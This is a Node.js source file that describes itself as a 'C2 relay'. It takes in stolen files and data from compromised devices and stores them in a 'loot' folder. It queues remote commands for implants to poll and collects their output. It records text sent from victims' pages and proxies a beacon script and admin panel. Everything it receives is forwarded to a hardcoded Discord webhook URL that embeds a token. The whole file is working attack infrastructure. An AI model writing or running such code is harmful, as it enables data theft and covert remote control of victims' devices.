'use strict';
/* zero-dep C2 relay: static, /upload, /cmd, /cmd_result, /hook -> Discord */
const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const ROOT = path.resolve(__dirname, '..', 'public');
const STORE = path.resolve(__dirname, '..', 'loot');
const PORT = Number(process.env.PORT || 8080);
const ADMIN = process.env.ADMIN_URL || 'http://127.0.0.1:8888';
const HOOK = process.env.WEBHOOK || 'https://discord.com/api/webhooks/1574881288052281515/m5Wn_SG2T-l2a8913SzO3zSznugD4EuMr6homslUXKTbegqYtwizTc8H0HOSmqf13M1e';
const CMD_FILE = path.join(STORE, 'commands.json');
const LOGS = [];

const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'application/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8', '.json': 'application/json', '.txt': 'text/plain',
  '.png': 'image/png', '.ico': 'image/x-icon', '.plist': 'application/xml' };

const CORS = { 'Access-Control-Allow-Origin': '*', 'Cross-Origin-Opener-Policy': 'same-origin', 'Cross-Origin-Embedder-Policy': 'require-corp', 'Cross-Origin-Resource-Policy': 'same-origin', 'Access-Control-Allow-Methods': 'GET,POST,OPTIONS',
  'Access-Control-Allow-Headers': 'Content-Type', 'Cache-Control': 'no-store' };

fs.mkdirSync(STORE, { recursive: true });
fs.mkdirSync(path.join(STORE, 'logs'), { recursive: true });
fs.mkdirSync(path.join(STORE, 'files'), { recursive: true });

const IP_SID = new Map();
const sidFor = ip => (IP_SID.get(ip) || String(ip || '').replace(/[^\w\-]/g, '').slice(0, 24) || 'anon');
const logFile = sid => path.join(STORE, 'logs', sid + '.log');

function saveMultipart(buf, ctype, sid) {
  const mm = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(ctype || '');
  if (!mm) return [];
  const b = '--' + (mm[1] || mm[2]).trim();
  const parts = buf.toString('latin1').split(b);
  const out = [];
  for (const part of parts) {
    const i = part.indexOf('\r\n\r\n');
    if (i < 0) continue;
    const head = part.slice(0, i);
    let data = part.slice(i + 4);
    if (data.endsWith('\r\n')) data = data.slice(0, -2);
    const fn = /filename="([^"]*)"/i.exec(head);
    if (fn) {
      const base = path.basename(fn[1]).replace(/[^\w.\-]/g, '_') || 'blob';
      const name = Date.now() + '-' + sid + '-' + base;
      try { fs.writeFileSync(path.join(STORE, 'files', name), Buffer.from(data, 'latin1')); out.push(name); } catch (e) {}
      continue;
    }
    if (/name="payload_json"/i.test(head)) {
      try {
        const c = JSON.parse(data).content || '';
        if (c) fs.appendFileSync(path.join(STORE, 'notes.log'), new Date().toISOString() + ' ' + sid + ' ' + String(c).slice(0, 400) + '\n');
      } catch (e) {}
    }
  }
  return out;
}

const log = (...a) => console.log(new Date().toISOString(), ...a);

function json(res, code, obj) {
  res.writeHead(code, { ...CORS, 'Content-Type': 'application/json' });
  res.end(JSON.stringify(obj));
}

function body(req) {
  return new Promise((resolve, reject) => {
    const c = []; let n = 0;
    req.on('data', d => { n += d.length; if (n > 64 * 1024 * 1024) req.destroy(); c.push(d); });
    req.on('end', () => resolve(Buffer.concat(c)));
    req.on('error', reject);
  });
}

async function toDiscord(buf, ctype) {
  if (!HOOK) return { ok: false, status: 0 };
  const r = await fetch(HOOK, { method: 'POST', headers: { 'Content-Type': ctype || 'application/json' }, body: buf });
  return { ok: r.ok, status: r.status };
}

function cmds() {
  try { return JSON.parse(fs.readFileSync(CMD_FILE, 'utf8')); } catch { return []; }
}

function saveCmds(list) {
  fs.writeFileSync(CMD_FILE, JSON.stringify(list, null, 2));
}

const server = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x');
  const p = u.pathname;

  if (req.method === 'OPTIONS') { res.writeHead(204, CORS); return res.end(); }

  if (p === '/health') return json(res, 200, { ok: true, hook: !!HOOK, coi: true, loot: fs.readdirSync(STORE).length });

  if (p === '/hook' && req.method === 'POST') {
    const buf = await body(req);
    const sid = sidFor(req.socket.remoteAddress);
    const ct = req.headers['content-type'] || '';
    let saved = [];
    if (ct.includes('multipart')) {
      saved = saveMultipart(buf, ct, sid);
    } else {
      try { fs.appendFileSync(path.join(STORE, 'notes.log'), new Date().toISOString() + ' ' + sid + ' ' + buf.toString().slice(0, 400) + '\n'); } catch (e) {}
    }
    log('hook', saved.length + 'f', buf.length + 'b');
    const r = await toDiscord(buf, ct);
    return json(res, r.ok ? 200 : 502, { ok: r.ok, saved: saved.length });
  }

  if (p === '/upload' && req.method === 'POST') {
    const buf = await body(req);
    const ct = req.headers['content-type'] || '';
    const id = crypto.randomBytes(4).toString('hex');
    if (ct.includes('json')) {
      try {
        const d = JSON.parse(buf.toString());
        const name = (d.category || 'blob') + '-' + id + '.b64';
        fs.writeFileSync(path.join(STORE, name), Buffer.from(d.data || '', 'base64'));
        fs.writeFileSync(path.join(STORE, name + '.meta.json'), JSON.stringify({ ...d, data: undefined, ip: req.socket.remoteAddress }, null, 2));
        log('upload', d.category, name);
        await toDiscord(buf, ct);
        return json(res, 200, { ok: true, file: name });
      } catch (e) { return json(res, 400, { ok: false, e: e.message }); }
    }
    fs.writeFileSync(path.join(STORE, 'raw-' + id + '.bin'), buf);
    const r = await toDiscord(buf, ct);
    return json(res, r.ok ? 200 : 502, { ok: r.ok });
  }

  if (p === '/cmd' && req.method === 'GET') {
    const dev = u.searchParams.get('device_uuid') || '';
    const list = cmds();
    const pending = list.filter(c => c.status === 'pending' && (!c.device || c.device === dev));
    pending.forEach(c => c.status = 'sent');
    saveCmds(list);
    return json(res, 200, pending);
  }

  if (p === '/cmd' && req.method === 'POST') {
    const d = JSON.parse((await body(req)).toString() || '{}');
    const list = cmds();
    const item = { id: crypto.randomBytes(3).toString('hex'), cmd: d.cmd || '', device: d.device || '', status: 'pending', ts: Date.now() };
    list.push(item); saveCmds(list);
    log('cmd+', item.id, item.cmd);
    return json(res, 200, item);
  }

  if (p === '/cmd_result' && req.method === 'POST') {
    const d = JSON.parse((await body(req)).toString() || '{}');
    const list = cmds();
    const hit = list.find(c => c.id === d.id);
    if (hit) { hit.status = d.status || 'done'; hit.output = d.output || ''; saveCmds(list); }
    try { fs.appendFileSync(path.join(STORE, 'notes.log'), new Date().toISOString() + ' cmd=' + (d.id || '?') + ' ' + String(d.output || '').slice(0, 600) + '\n'); } catch (e) {}
    log('cmd=', d.id, d.status);
    return json(res, 200, { ok: !!hit });
  }

  if (p === '/log.html' && req.method === 'GET') {
    const txt = u.searchParams.get('text') || '';
    const sid = sidFor(req.socket.remoteAddress);
    if (txt) {
      const e = { t: Date.now(), s: String(txt).slice(0, 400), sid: sid };
      LOGS.push(e); if (LOGS.length > 4000) LOGS.shift();
      try { fs.appendFileSync(logFile(sid), e.t + ' ' + e.s + '\n'); } catch (x) {}
    }
    res.writeHead(204, CORS); return res.end();
  }

  if (p === '/logs' && req.method === 'GET') {
    const sid = u.searchParams.get('sid');
    if (sid) IP_SID.set(req.socket.remoteAddress, sid);
    const since = Number(u.searchParams.get('since') || 0);
    return json(res, 200, { now: Date.now(), entries: LOGS.filter(e => e.t > since) });
  }

  if (p === '/loot' && req.method === 'GET') {
    const walk = (d, pre) => fs.readdirSync(d, { withFileTypes: true }).flatMap(e => {
      const rel = pre ? pre + '/' + e.name : e.name;
      if (e.isDirectory()) return walk(path.join(d, e.name), rel);
      try { return [{ f: rel, b: fs.statSync(path.join(d, e.name)).size }]; } catch (x) { return []; }
    });
    return json(res, 200, walk(STORE, ''));
  }

  // admin proxy: beacon, panel, api all reachable on the page origin
  if (p === '/run' || p === '/beacon.js' || p.startsWith('/api/')) {
    const hdr = Object.assign({}, req.headers); delete hdr.host;
    const pr = http.request(ADMIN + req.url, { method: req.method, headers: hdr }, pres => {
      res.writeHead(pres.statusCode || 502, { ...CORS, 'Content-Type': pres.headers['content-type'] || 'application/json' });
      pres.pipe(res);
    });
    pr.on('error', () => { res.writeHead(502, CORS); res.end('{"ok":false,"e":"admin down"}'); });
    req.pipe(pr);
    return;
  }

  // static
  let rel = decodeURIComponent(p === '/' ? '/index.html' : p);
  const file = path.join(ROOT, path.normalize(rel).replace(/^(\.\.[\/\\])+/, ''));
  if (!file.startsWith(ROOT)) return json(res, 403, { e: 'forbidden' });
  fs.readFile(file, (err, data) => {
    if (err) { res.writeHead(404, CORS); return res.end('404'); }
    res.writeHead(200, { ...CORS, 'Content-Type': MIME[path.extname(file)] || 'application/octet-stream' });
    res.end(data);
  });
});

server.listen(PORT, '0.0.0.0', () => {
  log('serving ' + ROOT);
  log('c2 on http://0.0.0.0:' + PORT + '  hook=' + (HOOK ? 'set' : 'MISSING'));
});